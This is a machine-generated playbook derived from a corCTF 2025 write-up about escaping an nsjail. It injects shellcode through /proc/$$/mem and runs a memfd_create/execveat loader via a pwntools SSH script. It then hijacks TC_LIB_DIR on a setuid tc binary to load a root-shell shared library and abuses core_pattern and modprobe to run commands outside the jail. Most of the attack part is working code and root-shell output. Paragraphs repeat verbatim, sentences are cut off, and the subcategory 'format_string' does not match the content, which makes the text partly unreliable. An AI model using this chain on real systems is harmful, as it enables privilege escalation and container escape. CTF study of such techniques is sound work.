# tua cugina systems

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9BDF162A5DF7D6F7`
> Repository: nobodyisnobody/write-ups
> Original path: corCTF.2025/pwn/tua-cugina-systems/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/corCTF.2025/pwn/tua-cugina-systems/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** CorCTF.2025
**Difficulty:** 

## Description

We were provided a qemu VM running a [nsjail][https://nsjail.dev/] linux system. So we are in a jail from which we have to escape. We have userrights when we land in the nsjail, and it's a read only filesystem. We can not create any files anywhere, even /tmp/ or /dev/shm/ are impossible. (actually /dev directory is not mounted) Many actions were also restricted by nsjail configuration , so this is a very restrictive nsjail..

## Concept

We were provided a qemu VM running a [nsjail][https://nsjail.dev/] linux system. So we are in a jail from which we have to escape. We have userrights when we land in the nsjail, and it's a read only filesystem. We can not create any files anywhere, even /tmp/ or /dev/shm/ are impossible. (actually /dev directory is not mounted) Many actions were also restricted by nsjail configuration , so this is a very restrictive nsjail..

## Objective

Reproduce the documented solution for tua cugina systems and recover the flag.

## Prerequisites

- We were provided a qemu VM running a [nsjail][https://nsjail.dev/] linux system. So we are in a jail from which we have to escape. We have userrights when we land in the nsjail, and it's a read only filesystem. We can not create any files anywhere, even /tmp/ or /dev/shm/ are impossible. (actually /dev directory is not mounted) Many actions were also restricted by nsjail configuration , so this is

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - How to do a privilege escalation
- 1 - How to do a privilege escalation (command 2)
- 1 - How to do a privilege escalation (command 3)
- 2 - How to execute our payload

## Tools

python, pwntools, strings, file, git

## Phases

### privilege_escalation: 1 - How to do a privilege escalation

The challenge's author leave a hint in challenge description: The folks at Tua Cugina Systems believe that if a binary isn't listed on GTFObins, then it's safe to slap the SUID bit on it and throw it into an nsjail. They're convinced no one can break out. Your mission? Prove them wrong. So this hint us to use some GTFObins like trick to do privilege escalation. Exploring this vm, we can find a fake "kernel exploit" in the /home/user directory, nice trolling. 🤡 And a setuid binary tc: so this is

```bash
user ツ TCSystems:~$ ls -al /sbin/tc
-rwsr-sr-x    1 root     root        374216 Jun  6  2006 /sbin/tc
user ツ TCSystems:~$ tc -V
tc utility, iproute2-ss170905
```

**Expected:** returned by tc -vcommand we identify that it was probably from iproute2source code version around 2017-09-05.

### privilege_escalation: 1 - How to do a privilege escalation (command 2)

The challenge's author leave a hint in challenge description: The folks at Tua Cugina Systems believe that if a binary isn't listed on GTFObins, then it's safe to slap the SUID bit on it and throw it into an nsjail. They're convinced no one can break out. Your mission? Prove them wrong. So this hint us to use some GTFObins like trick to do privilege escalation. Exploring this vm, we can find a fake "kernel exploit" in the /home/user directory, nice trolling. 🤡 And a setuid binary tc: so this is

```bash
git clone git://git.kernel.org/pub/scm/network/iproute2/iproute2.git
cd iproute2
git switch -c 01e5409371270eb59179fb2a63f2827a63368b70
```

**Expected:** returned by tc -vcommand we identify that it was probably from iproute2source code version around 2017-09-05.

### privilege_escalation: 1 - How to do a privilege escalation (command 3)

The challenge's author leave a hint in challenge description: The folks at Tua Cugina Systems believe that if a binary isn't listed on GTFObins, then it's safe to slap the SUID bit on it and throw it into an nsjail. They're convinced no one can break out. Your mission? Prove them wrong. So this hint us to use some GTFObins like trick to do privilege escalation. Exploring this vm, we can find a fake "kernel exploit" in the /home/user directory, nice trolling. 🤡 And a setuid binary tc: so this is

```c
const char *get_tc_lib(void)
{
    const char *lib_dir;

    lib_dir = getenv("TC_LIB_DIR");
    if (!lib_dir)
        lib_dir = LIBDIR "/tc/";

    return lib_dir;
}
```

**Expected:** returned by tc -vcommand we identify that it was probably from iproute2source code version around 2017-09-05.

### analysis: 2 - How to execute our payload

Ok, so we find an easy way to get privilege escalation, but first... how to execute our payload. The full file system is read-only, we can not create any files or directory.. To complicate things a bit more, the VM has no access to internet, we can only access it via the ssh port. So how to execute a payload, shellcode, or binary? Well there is a clever trick, known since ancient times by hackers, neuromancers and "ghost-in-the-machine" invokers to inject a shellcode in bash running process via

```bash
cd /proc/$$;read amem;echo agFfV1hIjTUKAAAAaBAAAABaDwXr/khlbGxvIFdvcmxkICEhIQA=|base64 -d|dd bs=1 seek=$[`echo $a|cut -d" " -f9`]>&3
```

### analysis: 2 - How to execute our payload (command 2)

Ok, so we find an easy way to get privilege escalation, but first... how to execute our payload. The full file system is read-only, we can not create any files or directory.. To complicate things a bit more, the VM has no access to internet, we can only access it via the ssh port. So how to execute a payload, shellcode, or binary? Well there is a clever trick, known since ancient times by hackers, neuromancers and "ghost-in-the-machine" invokers to inject a shellcode in bash running process via

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
context.update(arch="amd64", os="linux")
#context.log_level="debug"

shellcode1 = asm('''
memfd:
/* memfd_create,  create a file mmapped in memory*/
        xor esi,esi
        xor eax,eax
        mov ax,319
        mov rdi,rsp
        syscall
        mov ebp,eax             /* store memfd fd in ebp */

/* convert hexadecimal to binary (sorry for ugly code)*/
read:
	xor edi,edi
        mov rsi,rsp
        xor eax,eax
        push 2
        pop rdx
        syscall
	mov al,[rsi]
        cmp al,0xa		/* if char is carriage return, ignore it (newline) and continue reading */
	jz  read
	cmp al,0x2e             /* char "." indicates end of file */
	jz execveat

/* hexadecimal to binary, convert first char */
	sub al,0x30
	cmp al,9
	jle good
	sub al, 0x27
good:
	shl al,4
	mov bl,[rsi+1]
	sub bl,0x30
	cmp bl,9
	jle good2
	sub bl, 0x27
good2:
	or al,bl
	mov [rsi],al

/* write the byte converted to memfd file */
        mov  edi,ebp
        push 1
        pop rax
	push 1
	pop rdx
        syscall
        jmp read  /* continue reading next byte */

execveat:
        push    rbp
        pop     rdi
        xor eax,eax
        cdq
        mov ax,322
        push rdx
        pop r10
        xor     ecx,ecx
        mov     ch,0x10
        push rcx
        pop r8
        push rdx
        mov rsi,rsp
        syscall
''')

ssh_conn = ssh(host='i-heart-pwn.ctfi.ng', user='tua-cugina', auth_none=True)
shell = ssh_conn.shell()
print("booting wait...")

cmd = 'cd /proc/$$;read amem;echo '+b64e(shellcode1)+'|base64 -d|dd bs=1 seek=$[`echo $a|cut -d" " -f9`]>&3'

shell.sendlineafter(b'm$ ', cmd.encode())

shell.recvuntil(b'out\r\r\n', drop=True)

# send data line by line in hexadecimal
with open(f"exploit2", 'rb') as f:
 while True:
   chunk = f.read(32)
   if not chunk:
      break  # EOF reached
   hex_chunk = enhex(chunk)
   shell.sendline(hex_chunk.encode()+b'\x0a')  # Or replace with your sending l
shell.sendline(b'..')
shell.recvuntil(b'..', drop=True)

shell.interactive()
```

### analysis: 2 - How to execute our payload (command 3)

Ok, so we find an easy way to get privilege escalation, but first... how to execute our payload. The full file system is read-only, we can not create any files or directory.. To complicate things a bit more, the VM has no access to internet, we can only access it via the ssh port. So how to execute a payload, shellcode, or binary? Well there is a clever trick, known since ancient times by hackers, neuromancers and "ghost-in-the-machine" invokers to inject a shellcode in bash running process via

```bash
PWNLIB_NOTERM=1 python3 upload.py
```

### privilege_escalation: 3 - Now, go back to the privilege escalation.

Ok so now, we are able to upload an elf executable binary, and execute it on the remote VM. That's good. So how can we inject a custom shared library in the tc setuid binary, knowing that we can not write any files, anywhere in the VM. Well the solution is again memfd_create(). We can create a shared library fully mapped in memory without touching disk. This shared library is a simple classic payload for privilege escalation: When it will be loaded by dlopen() in the get_exec_kind() function, th

```c
#include 
#include 
#include 
#include 

// Constructor function to be called when the library is loaded
void __attribute__((constructor)) exploit() {
    // Print a message indicating the library was loaded
    printf("Exploit triggered!\n");
    // Execute /bin/bash with root privileges (since tc is setuid)
    setuid(0);      // Set effective UID to root
    setreuid(0, 0); // Set real and effective UID to root
    setgid(0);      // Set effective GID to root
    setregid(0, 0); // Set real and effective GID to root
    setgroups(0, NULL); // Remove all supplementary groups

    execve("/bin/bash", NULL, NULL); // Launch a shell
}
```

**Expected:** root ツ TCSystems:/proc/1# id
id
uid=0(root) gid=0(root)

### privilege_escalation: 3 - Now, go back to the privilege escalation. (command 2)

Ok so now, we are able to upload an elf executable binary, and execute it on the remote VM. That's good. So how can we inject a custom shared library in the tc setuid binary, knowing that we can not write any files, anywhere in the VM. Well the solution is again memfd_create(). We can create a shared library fully mapped in memory without touching disk. This shared library is a simple classic payload for privilege escalation: When it will be loaded by dlopen() in the get_exec_kind() function, th

```c
char buf[256];
...
snprintf(buf, sizeof(buf), "%s/e_%s.so", get_tc_lib(), name);
```

**Expected:** root ツ TCSystems:/proc/1# id
id
uid=0(root) gid=0(root)

### privilege_escalation: 3 - Now, go back to the privilege escalation. (command 3)

Ok so now, we are able to upload an elf executable binary, and execute it on the remote VM. That's good. So how can we inject a custom shared library in the tc setuid binary, knowing that we can not write any files, anywhere in the VM. Well the solution is again memfd_create(). We can create a shared library fully mapped in memory without touching disk. This shared library is a simple classic payload for privilege escalation: When it will be loaded by dlopen() in the get_exec_kind() function, th

```bash
////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////proc/8/fd/5
```

**Expected:** root ツ TCSystems:/proc/1# id
id
uid=0(root) gid=0(root)

### analysis: 4 - The Prison Break sequence, how to escape nsjail ?

well last sequence, how to escape from this nsjail sh..? I will economize you the full list of all the non-working things we tried, before finding a trick that worked.. it's basically a variant of this method: https://pwning.systems/posts/escaping-containers-for-fun/ as /proc is writable in our nsjail, and that we are now root. we will write a custom command in /proc/sys/kernel/core_pattern that will be executed in case of a process crash.. we will also write a simple script in the entry /proc/s

```bash
PAYLOAD TRANSFORMATIONS                          EXECUTION STAGES
 ──────────────────────────────────────         ──────────────────────────────────────

  SSH into jailed environment (RO FS)   ─────▶  [ Entry Point ]

  Shellcode written into /proc/[pid]/mem ─────▶  [ Stage 1 Injection ]

  Hex-encoded ELF payload                ─────▶  [ Stage 2 Loader ]
  ↓ decoded → raw binary                        memfd_create + execveat
                                                 → run decoded ELF in memory

  Exploit2 ELF crafts TC_LIB_DIR path    ─────▶  [ Exploit2 ELF ]
  pointing to /proc/.../fd                        prepares environment for tc

  Attacker’s .so staged in memory        ─────▶  [ Privilege Escalation ]
                                                 tc (setuid-root) dlopens attacker .so

  .so constructor: setuid(0) + bash      ─────▶  [ Root Shell ]
                                                 executes with root inside jail

  Malicious script written for           ─────▶  [ Jail Escape ]
  core_pattern / modprobe                         crash triggers kernel helper
                                                 → execution outside jail
                                                 → FLAG retrieved 🎉
```

**Expected:** PWNLIB_NOTERM=1 python3 upload.py
[x] Connecting to i-heart-pwn.ctfi.ng on port 22
[+] Connecting to i-heart-pwn.ctfi.ng on port 22: Done
[x] Opening new channel: 'shell'
[+] Opening new channel: 'shell': Done
booting wait...
[*] Switching to interactive mode

////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////////proc/8/fd/5
Exploit triggered!
bash: cannot set terminal process group (1): Not a tty
bash: no job control in this shell
root ツ TCSystems:/proc/1# 
root ツ TCSystems:/proc/1# id
id
uid=0(root) gid=0(root)
root ツ TCSystems:/proc/1# echo '|/bin/busybox sh /proc/sys/kernel/modprobe' > /proc/sys/kernel/core_pattern
 /proc/sys/kernel/core_pattern
root ツ TCSystems:/proc/1# echo '/bin/busybox cat /root/* > /proc/sys/kernel/modprobe' > /proc/sys/kernel/modprobe

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `corCTF.2025/pwn/tua-cugina-systems/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/corCTF.2025/pwn/tua-cugina-systems/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
